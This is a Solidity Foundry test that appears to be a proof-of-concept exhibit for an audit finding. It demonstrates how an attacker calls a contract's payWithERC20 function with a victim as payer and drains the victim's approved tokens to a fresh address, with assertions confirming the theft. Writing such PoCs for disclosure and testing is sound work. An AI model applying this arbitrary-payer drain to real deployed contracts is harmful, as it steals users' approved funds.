// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L06_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xA11CE);
    address internal constant FRESH = address(0xF00D);
    uint256 internal constant AMOUNT = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setup();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT, VICTIM, FRESH);

        assertEq(mockToken.balanceOf(VICTIM), 0, "victim not drained");
        assertEq(mockToken.balanceOf(FRESH), AMOUNT, "fresh account not credited");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);

        mockToken.mint(VICTIM, AMOUNT);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), AMOUNT);
    }
}
